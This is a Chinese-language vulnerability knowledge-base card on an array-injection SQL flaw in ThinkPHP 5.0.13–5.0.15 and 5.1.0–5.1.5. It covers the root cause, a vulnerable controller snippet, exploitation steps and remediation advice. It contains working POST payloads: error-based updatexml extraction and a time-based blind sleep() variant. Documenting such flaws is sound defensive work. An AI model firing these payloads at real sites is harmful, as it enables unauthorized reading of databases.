---
id: web-generic-sqli-thinkphp5-parsedata-inc-dec-array-injection
title: ThinkPHP 5.0.13-5.0.15 Builder::parseData inc/dec 数组注入：$val[1] 被当作增量字段表达式直接拼接进 INSERT/UPDATE
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp5-parsedata-inc-dec-array-injection
tags:
- php
- thinkphp
- sqli
- array-injection
- error-based
- updatexml
- insert
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: 5.0.13<=ThinkPHP<=5.0.15、5.1.0<=ThinkPHP<=5.1.5
verification:
  verified_by: verifier-V937
  verified_at: '2026-11-17T23:55:53+08:00'
  notes: 已对照原文全文及8张图核对：affected_versions(5.0.13-5.0.15、5.1.0-5.1.5)为原文明确标记；payload与图07 HackBar实测一致；parseData inc/dec分支、insert/update链路与图04-06代码一致。原文5.0.16修复段文字(增加key==val[1]判断)与图02 diff(去掉判断改用$item)方向不一致，卡片按两阶段如实记录，未强断单一形式；未自行复现
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp5-parsedata-inc-dec-array-injection/
draft: false
kb_aliases:
- ThinkPHP 5.0.16 安全更新注入
- parseData inc dec 注入
- ThinkPHP username[0]=inc
- ThinkPHP updatexml 数组注入
- TP5 insert 数组注入
---

## 一句话结论

ThinkPHP 5.0.15（及 5.0.13–5.0.15、5.1.0–5.1.5）的 `Builder::parseData()` 处理数据数组时，若某个值是形如 `[0=>'inc', 1=>X, 2=>N]` 的数组，会把 `X`（`$val[1]`）经 `parseKey()` 当作"要自增的字段名"直接拼进 SQL 表达式 `X + floatval($val[2])`；`parseKey()` 只给"干净"标识符加反引号，含括号/逗号的表达式原样透传，于是把用户可控数组传给 `insert()/update()` 数据时，`X=updatexml(...)` 即可在 VALUES/SET 位置执行报错注入。

## 原理

- **正常数据走参数绑定**：`parseData()` 对标量值统一 `$this->query->bind('data__'.$key, ...)` 并用 `:data__key` 占位符代替，正常 INSERT 值不会拼进 SQL。
- **数组值走特殊分支**：`elseif (is_array($val) && !empty($val))` 内按 `$val[0]` 分派：`exp` 直接返回 `$val[1]`；`inc` 返回 `$this->parseKey($val[1]) . '+' . floatval($val[2])`；`dec` 同理换成 `-`。这条路径完全绕过参数绑定，返回值直接成为 SQL 片段。
- **parseKey 为什么挡不住**：`parseKey()` 的设计用途是把"合法字段名"包上反引号；判断逻辑是键名不含 `, ' " * ( ) ` 空格` 等字符时才加反引号，否则原样返回。攻击者把 `$val[1]` 设为 `updatexml(1,concat(0x7e,user(),0x7e),1)` 时含括号逗号，函数原样透传，且 `floatval($val[2])` 保证后面拼出合法的 `+1`。
- **最终 SQL 拼接无过滤**：`Builder::insert()` 先 `parseData()` 得到 `$data`，再 `array_keys/array_values` 后直接 `implode(' , ')` 通过 `str_replace` 填进 `INSERT INTO %TABLE% (%FIELD%) VALUES (%DATA%)`；注入表达式落在 VALUES 位置被数据库求值。`update()` 的 SET 分支同样由 `parseData()` 产出，故 `username[0]=inc` 在 update 数据里也能触发。
- **修复思路**：5.0.16 起对 inc/dec 增加 `$key == $val[1]` 校验——增量字段必须等于数据自身的字段 key 才会拼接（文章"修复原理"）；后续提交进一步改为直接用数据字段名 `$item`，`$val[1]` 不再进入 SQL 字段位。
- **利用前提较窄**：数据数组必须是用户可控的数组形态（如 `input('post.username/a')` 或整体接收 `$_POST`），普通 `input('post.username')` 拿到的是标量、会走参数绑定，所以文章评价该洞"比较鸡肋"，但遇到整数组入库的写法即可利用。

## 触发条件

- ThinkPHP 5.0.13–5.0.15 或 5.1.0–5.1.5。
- 业务把用户可控数组传入 `insert()/update()` 的数据（例如 `input('post.username/a')`、`$request->post('.../a')` 或整体数组入库）；参数名需以数组形式提交（`username[0]=...`）。
- 数据库为 MySQL 且报错回显（debug 开启）时可用 `updatexml`/`extractvalue` 报错注入；无回显时可用时间盲注。

## 利用步骤

1. 找到把请求参数以数组形式写入数据库的功能点（注册、资料更新、表单批量入库等），确认接收处使用 `/a` 修饰符或直接接收整个数组。
2. 构造三元素数组：`[0]=inc`、`[1]=<SQL 表达式>`、`[2]=1`；POST 提交 `username[0]=inc&username[1]=updatexml(1,concat(0x7e,user(),0x7e),1)&username[2]=1`。
3. 观察响应：debug 打开时 PDOException 回显 `SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~root@localhost~'`，即注入成功并可回显数据。
4. 无回显时改时间盲注：`username[0]=inc&username[1]=If(ascii(substr(database(),1,1))=115,1,sleep(3))&username[2]=1`，按响应延迟逐字符提取。
5. 同一思路对 `update()` 的数据数组复用（`username[0]=inc/dec` 均可）。

## PoC

最小触发代码（控制器把请求参数按数组接收后整条入库）：

```php
// Register.php
$user->username = input('post.username/a');   // /a 强制转数组，关键
$result = [
    "username" => $user->username,
    "sex"      => input('post.sex'),
    "password" => input('post.password'),
];
db('users')->insert($result);                  // 数组值进入 Builder::parseData()
```

```text
POST /public/index.php/index/register/register
username[0]=inc&username[1]=updatexml(1,concat(0x7e,user(),0x7e),1)&username[2]=1
```

实际拼出的值片段等价于 `username = updatexml(...)+1`，被执行于 `INSERT INTO users (username,sex,password) VALUES (<expr>+1, ...)`；原文截图回显 1105 XPATH syntax error。时间盲注变体：

```text
username[0]=inc&username[1]=If(ascii(substr(database(),1,1))=115,1,sleep(3))&username[2]=1
```

## 变体与关联

- 变体：`$val[0]=dec` 走 `parseKey($val[1]).'-'.floatval($val[2])`，同样可控；`exp` 分支直接返回 `$val[1]`（框架设计上允许开发者在数据里写 SQL 表达式），业务若原样透传用户数组，等价于直接表达式注入。
- 版本面：5.1.x（5.1.0–5.1.5）同样受影响；5.0.16/5.1.6 起修复。
- 关联：`[[web-generic-sqli-thinkphp5-order-array-key-field-injection]]`（同为"数组元素进入字段名位"的 TP5 注入，sink 在 parseOrder）、`[[web-generic-sqli-thinkphp32-aggregate-setinc-param-injection]]`（TP3 的聚合/setInc 表达式拼接注入，同属 ThinkPHP 表达式位注入家族）、`[[web-php-framework-thinkphp-fetchsql-union-where-sqli]]`（fetchSql 生成 SQL 的未参数化拼接）。
- 边界：需要业务把数组传入数据层，实际站点命中率不高；原文实测环境为 5.0.1 演示工程 + 5.0.16 补丁对比，复现需按版本切换。

## 检测与防御

- 修复：升级到 ThinkPHP 5.0.16+/5.1.6+；升级后 inc/dec 的增量字段固定为数据字段名，`$val[1]` 不再进入 SQL。
- 代码审计：搜索 `input(.../a)`、`$request->post(.../a)`、`input('post.')`、`$_POST` 直接入库等写法，回溯数据是否整体进入 `insert()/update()`；重点看 inc/dec/exp 三元素数组能否由外部构造。
- 防御：入库数据统一走字段白名单/类型转换（`/s`、`/d`），禁止把请求数组原样作为 ORM 数据；WAF 对 `参数名[0]=inc|dec&参数名[1]=` 形态做告警；生产关闭 debug，避免报错注入回显。
